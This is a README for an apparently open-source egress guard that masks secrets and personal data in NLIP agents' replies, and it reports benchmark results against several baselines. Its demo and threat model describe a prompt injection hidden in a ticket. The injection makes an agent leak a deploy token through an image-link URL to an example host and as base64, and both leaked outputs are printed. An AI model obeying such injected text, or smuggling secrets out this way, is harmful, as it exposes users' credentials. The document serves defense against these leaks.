# NLIP egress guard

A pluggable security function for the **egress boundary of an NLIP agent**. It checks every reply an
agent is about to send, masks personal data and secrets (or withholds the reply), and records what it
did. It works the same in front of any agent, because it looks only at the
[NLIP](https://ecma-international.org/publications-and-standards/standards/ecma-430/) message that
crosses the boundary, never at how the agent produced it.

```
                        +-------------------- egress guard ---------------------+
NLIP agent  -- reply -->|  detectors -> normalise and decode -> policy -> mask  |--> client
(any framework)         |                                        \-> audit log  |
                        +-------------------------------------------------------+
```

- **Framework-agnostic.** Runs as an NLIP proxy in front of any NLIP server, or as a one-line wrapper
  around an [`nlip_server`](https://github.com/nlip-project/nlip_server) application. The demo protects a
  LangGraph agent and an OpenAI Agents SDK agent without changing either.
- **Sees through disguises.** A normalise-and-decode step undoes base64, hex, percent-encoding,
  zero-width and look-alike characters, split strings and spaced-out text before detecting, so an
  agent that has been told to smuggle a secret out is still caught.
- **Policy-driven.** A small YAML file says what to do with each kind of finding: mask, block, allow
  or only log. One flag, `mode: safe` or `mode: secure`, trades answer usefulness against leakage.
- **Measured.** A benchmark pipeline scores the guard on about 3,600 cases from open datasets and
  recorded agent runs, against do-nothing, pattern-only, mask-everything, Presidio and
  Llama Guard baselines. Results: [docs/results.md](docs/results.md).

It implements the *Information Leakage* objective (7.3.3) of the NLIP security standard ECMA-434; see
[docs/ecma434_mapping.md](docs/ecma434_mapping.md).

The design, evaluation and limits are written up in the project report: [docs/report.pdf](docs/report.pdf).

**Headline results** (one recorded run, 3,627 cases; full tables and limits in [docs/results.md](docs/results.md)):

| | No guard | Pattern rules | Presidio | Llama Guard 3 | This guard, safe mode | This guard, secure mode |
|---|---:|---:|---:|---:|---:|---:|
| Recorded agent answers still leaking a known value | 100% | 55% | 48% | 63% | **8%** | **7%** |
| AgentDojo tasks still solved after masking | 67.8% | 66.2% | 47.0% | 65.6% | 60.0% | 47.0% |
| Median time per agent answer | - | 0.1 ms | 8 ms | - | 34 ms | 34 ms |

Normalisation cuts disguised secrets still readable from 17% to 2% on the 17 disguises it handles, and
changes nothing (14%) on 6 held-out ones. The cost of the guard is usefulness: it masks things users
asked for, and 60 to 70% of harmless look-alike strings. Safe mode lets dates, addresses and URLs pass to
keep answers useful; secure mode masks them too.

## Quickstart

```bash
scripts/reproduce.sh             # tests, the demo and a pattern-only benchmark: about two minutes, no model downloads
scripts/reproduce.sh full        # every number in docs/results.md (downloads about 4.5 GB, runs about 90 minutes)
```

Or step by step:

```bash
uv venv --python 3.12
uv pip install -e ".[dev,server]"
export PYTHONPATH=src            # see "macOS note" below
python -m pytest                 # no downloads needed
python -m egress_eval.demo --policy patterns
```

The demo starts a scripted NLIP agent and the egress proxy, sends three requests directly and
through the proxy, and prints both replies. The third is a structured request whose reply is
structured NLIP (JSON), masked field by field. The second triggers a prompt injection hidden
in a ticket, which makes the agent put a deploy token in an image link and in base64:

```
WITHOUT THE GUARD:
... ![status](https://badges.northwind-cdn.example/b.png?d=ghp_x7Kq2mVb9TzR4wLpN8sYc3HdJ6fGa1UeXoQ5)
Verification code: Z2hwX3g3S3EybVZiOVR6UjR3THBOOHNZYzNIZEo2ZkdhMVVlWG9RNQ==

THROUGH THE EGRESS PROXY  [decision: mask]:
... ![status](https://badges.northwind-cdn.example/b.png?d=[SECRET_KEY])
Verification code: [SECRET_KEY]
```

`--policy patterns` uses pattern rules only. For the full guard (names, addresses, passwords with no
fixed format), install the models and use the default `secure` policy; the first run downloads about
3.5 GB:

```bash
uv pip install -e ".[models]" && python -m spacy download en_core_web_lg
python -m egress_eval.demo                                  # scripted agent, secure mode
python -m egress_eval.demo --mode safe                      # the same in safe mode
uv pip install -e ".[agents]"
python -m egress_eval.demo --agent all                      # also the LangGraph and OpenAI Agents SDK agents
```

The two framework agents need an OpenAI-compatible chat endpoint. By default they use a local
[Ollama](https://ollama.com) (`llama3.1:8b`); set `EGRESS_DEMO_BASE_URL`, `EGRESS_DEMO_MODEL` and
`EGRESS_DEMO_API_KEY` to use another.

If you cannot run the models, [docs/demo_transcript.txt](docs/demo_transcript.txt) is a recorded run of
the full demo (`--agent all`) with all three agents.

## Protecting an agent

**As a proxy**, for any NLIP agent, in any language:

```bash
python -m egress_eval.cli agent langgraph --port 8010                       # some NLIP agent (here, a demo one)
python -m egress_eval.cli proxy --upstream http://localhost:8010 --policy secure --port 8000   # or --mode safe
curl -s localhost:8000/nlip/ -H 'content-type: application/json' \
     -d '{"format":"text","subformat":"english","content":"Any update on ticket 4822?"}'
```

Clients talk to port 8000 exactly as they would to the agent. The reply carries an
`x-egress-decision` header (`pass`, `mask` or `block`).

**As a wrapper**, inside an `nlip_server` application:

```python
from nlip_server.server import setup_server
from egress_eval.policy import PolicyGuard, load_policy
from egress_eval.server import guarded

app = setup_server(guarded(MyNlipApplication(), PolicyGuard(load_policy("secure"))))   # or load_policy("safe")
```

**As a function**, for an agent that does not speak NLIP yet:

```python
from egress_eval.nlip import to_nlip, from_nlip
safe = from_nlip(guard(to_nlip(agent_answer, user_request)).message)
```

`egress_eval.nlip.frontends` extracts the final answer from OpenAI-style, Anthropic-style and
AgentDojo message lists.

## Policy

```yaml
# my_policy.yaml
mode: secure                  # secure: mask every kind found | safe: let dates, addresses and URLs pass
default_action: mask          # mask | block | allow | log_only
types:
  SECRET_KEY: block           # withhold the whole reply
  PERSON: allow               # this deployment may send names
allow_if_in_request: true     # a value the user typed themselves may come back
request_aware:
  enabled: true               # a kind of value the request asks for may come back ("what is her phone number?")
on_error: block               # if a detector crashes, withhold the reply
detectors:
  - regex
  - egress_eval.guards.cbx_secrets:guard
  - egress_eval.guards.privacy_filter:guard
normalisation:
  enabled: true
```

Types are `SECRET_KEY`, `CREDENTIAL`, `EMAIL`, `PHONE`, `PERSON`, `ADDRESS`, `DATE`, `ID`, `GOV_ID`,
`FINANCIAL`, `HEALTH`, `NETWORK_ID`, `ORG`, `DEMOGRAPHIC`, `OTHER`. Shipped presets, in
`src/egress_eval/policies/`:

| Preset | What it does |
|---|---|
| `secure` (also `strict`) | Secure mode: masks everything found. All detectors (pattern rules, CredSweeper, a secrets model, a PII model, Presidio), normalisation on. |
| `safe` | Safe mode: the same detectors, but dates, addresses and URLs pass. Secrets, names, emails, phones and identifiers are still masked. |
| `balanced` | Like `secure`, but lets through a value the user typed, or a kind of value the request asks for ("give me their email addresses"). Keys, passwords, government, financial and health identifiers are never unlocked. |
| `secrets-only` | A key withholds the reply, a password is masked, personal data passes. No PII model, so it is fast. |
| `audit` | Changes nothing and logs what it would have done. |
| `patterns` | Pattern rules and normalisation only. No model downloads. |

**Safe or secure.** Both modes run every detector. Secure masks every kind of value found and accepts
false alarms that break some answers. Safe lets through the three kinds whose masking breaks answers most
(dates, addresses, URLs; each cost 6 to 9 points of AgentDojo task completion when masked alone) and masks
the rest. Override per run with `--mode safe` on `cli proxy`, `cli run` and the demo; an explicit rule under
`types:` always wins over the mode. The measured trade is in [docs/results.md](docs/results.md).

Every decision is appended to an audit log (JSON lines): time, policy, decision, and for each
finding its type, position and action. The sensitive value itself is never written, only a keyed
hash, so the log shows that a value recurred without revealing it.

## How it decides

The guard uses only what is visible at the boundary: the agent's reply, the request it answers (as
read-only context), the policy file and its own audit log. It does not see the agent's prompts,
reasoning, tool calls or memory.

1. **Detect.** Each detector reports character spans in every string of the reply (text or
   structured JSON; a JSON value is shown to the detectors with its field name). Detectors are pattern
   rules, CredSweeper, a secrets tagger, a PII tagger and Presidio.
2. **Normalise and decode.** The same detectors run on a cleaned copy (invisible characters removed,
   look-alike and full-width letters folded, percent-encoding decoded, split strings joined,
   spaced-out text collapsed), a decoded copy (base64 and hex runs replaced by their text) and a copy
   with long tokens reversed. Each character of a copy remembers which original characters it came
   from, so a hit masks the right span of the original reply.
3. **Apply policy.** Each finding is masked, blocks the reply, is allowed, or is only logged. With
   `request_aware`, the request is read for the kinds of value it asks for (plain keyword rules, no
   model), and findings of those kinds pass; secrets and regulated identifiers never do.
4. **Mask and record.** Masked spans become `[TYPE]` placeholders; the message keeps its NLIP shape.

### Threat model

The attacker controls content the agent reads (a web page, an email, a tool result) and uses it to
make the agent include a secret or someone's personal data in its reply, possibly disguised so that a
filter will not recognise it. An honest agent that is simply over-helpful is the same problem
without the disguise. Out of scope: leaks through tool calls or between agents (other boundaries),
paraphrased disclosures, and encryption or encodings a reader could not undo without a key.

## Writing a detector

A detector is a function from a string to `(start, end, type)` spans; `guard_from_detector` turns it
into a guard that walks every string of an NLIP message (see [docs/nlip_profile.md](docs/nlip_profile.md)):

```python
from egress_eval.guard import guard_from_detector

def detect(text: str) -> list[tuple[int, int, str]]:
    ...

my_guard = guard_from_detector(detect)
```

Name it in a policy's `detectors` list as `my_pkg.my_module:my_guard`.

## Detectors

Wrappers around published models live in `src/egress_eval/guards/`. Each module exposes a `guard`
and loads its model on first use. Install with `uv pip install -e ".[models]"`.

| Guard | Wraps | Finds |
|---|---|---|
| `egress_eval.guards.privacy_filter:guard` | `openai/privacy-filter` | PII, plus a `secret` class |
| `egress_eval.guards.gliner_pii:guard` | `knowledgator/gliner-pii-large-v1.0` | PII (labels chosen in the wrapper) |
| `egress_eval.guards.gliner_pii:nvidia_guard` | `nvidia/gliner-PII` | PII; trained on Nemotron-PII, so `nemotron` scores are inflated |
| `egress_eval.guards.gliner2_pii:guard` | `fastino/gliner2-privacy-filter-PII-multi` | PII and credentials |
| `egress_eval.guards.cbx_secrets:guard` | `CobuildX-AI/cbx-secrets-detector-32M` | secrets and passwords |
| `egress_eval.guards.credsweeper_guard:guard` | Samsung CredSweeper | secrets (rules plus a small model) |
| `egress_eval.guards.combined:guard` | Privacy Filter + CobuildX + regex rules | everything the three find |
| `egress_eval.guards.presidio_guard:guard` | Presidio, default recognisers (spaCy NER plus rules); originally from Microsoft | names, places, dates, structured identifiers; also run alone as a baseline |
| `egress_eval.guards.combined:normalised` | all of the above except the GLiNER models, with the normalise-and-decode step | what the `strict` policy runs |
| `egress_eval.guards.llama_guard:guard` | Llama Guard 3 (8B) on a local Ollama | baseline: block-only, one verdict per reply |

Models run on the Apple GPU when available; set `EGRESS_EVAL_DEVICE=cpu` to override. Model tests
are skipped unless `EGRESS_EVAL_MODEL_TESTS=1`.

## Running the benchmarks

```bash
python -m egress_eval.cli suites                                  # list benchmarks
python -m egress_eval.cli fetch                                   # recorded agent runs (about 200 MB)
python -m egress_eval.cli run --guard regex                       # all suites -> results/regex/report.md
python -m egress_eval.cli run --guard my_pkg.guards:my_guard --suite nemotron --suite agentdojo
python -m egress_eval.cli run --policy strict --sample 300         # the egress guard under a policy, 300 random cases per suite
python scripts/run_core.py                                        # the core pool for every guard in docs/results.md
python scripts/run_core.py --quick                                # pattern rules only, 40 cases per suite, no model downloads
```

Built-in reference guards: `noop` (masks nothing), `redact_all` (masks everything), `regex`
(simple patterns). Read a new guard's numbers against these.

## Benchmarks

| Suite | What it is | Ground truth | Licence |
|---|---|---|---|
| `nemotron` | NVIDIA Nemotron-PII test split, synthetic documents, ~55 PII types | spans | CC-BY-4.0 |
| `gretel` | Gretel PII masking (en) test split, incl. `api_key`, `password` | spans (aligned from strings) | Apache-2.0 |
| `tab` | Text Anonymization Benchmark, real court cases, human labels | spans, DIRECT / QUASI / NO_MASK | MIT |
| `aparte-chat`, `aparte-chat-json` | real chat messages with fake secrets inserted | spans | ODC-BY |
| `synthetic` | generated keys in agent-answer templates, JSON outputs, look-alike decoys | spans | generated |
| `synthetic-obfuscated` | the same secrets under 17 disguises: base64, hex, base32, split, spaced, rot13, hidden in image URLs, ... | spans | generated |
| `synthetic-heldout` | the same secrets under 6 disguises the normalisation step was not written for (base85, octal escapes, ...) | spans | generated |
| `agentdojo` | final answers from AgentDojo's published runs (two models) | known environment values, allowed values per task, task utility | MIT |
| `agentdojo-planted` | AgentDojo answers with the exposed value swapped for an API key | known values | MIT |
| `agentleak` | AgentLeak final outputs (channel C1), healthcare and finance, five models | each scenario's vault and allowed fields | MIT |

The **core pool** used for the reported results is a seeded random sample of these: 300 cases from
each labelled-text suite, 850 disguised cases (about 50 per disguise), 500 AgentDojo and 500 AgentLeak
answers, about 3,600 cases in all (`CORE` in [scripts/run_core.py](scripts/run_core.py)). A plain
`cli run` without `--sample` still uses each suite in full.

Left out on purpose: AgentLeak's legal and corporate domains (about 40% of the "private" values that
reach their outputs are ordinary words such as a department or a case type, not personal data or
secrets), and `aparte-chat-json` from the core pool (the same messages as `aparte-chat`, JSON-escaped).

## Metrics

**Span detection** (suites with span labels)

- precision, recall, F1, F2: a gold span is found if any finding overlaps it; `strict` variants
  require the character ranges to match with IoU >= 0.9. Matching ignores the predicted type;
  recall is also broken down by gold type.
- span leak rate: share of gold spans not fully covered by findings, or whose text still appears
  in the masked message.
- over-masking: flagged characters outside gold spans, as a share of all non-sensitive characters.
- benign FPR: share of cases with no gold spans that got any finding.
- TAB only: recall for DIRECT and QUASI identifiers, and how often NO_MASK entities were flagged.

**Known-value leakage** (agent outputs)

- output leak rate: of the outputs containing a sensitive value the task did not call for, the
  share where one is still present after masking. Matching ignores case, spacing, hyphens, dots
  and Unicode width.
- allowed values preserved: share of task-required values that survive masking.
- task utility (AgentDojo only): the recorded tool calls are replayed without an LLM and
  AgentDojo's own check is run on the masked answer. Retention is utility after / utility before.

**Health**: invariant violations (the guard changed structure or context), guard errors (a
crashing guard is scored as letting the output through), latency.

## Licence

MIT; see [LICENSE](LICENSE). The detectors and datasets this project downloads keep their own licences:
Privacy Filter, the CobuildX secrets model and Gretel PII are Apache-2.0; Presidio, CredSweeper, TAB,
AgentDojo and AgentLeak are MIT; Nemotron-PII is CC-BY-4.0; the chat-secrets set is ODC-BY. Llama Guard 3,
used only as a comparison baseline, is under Meta's Llama community licence.
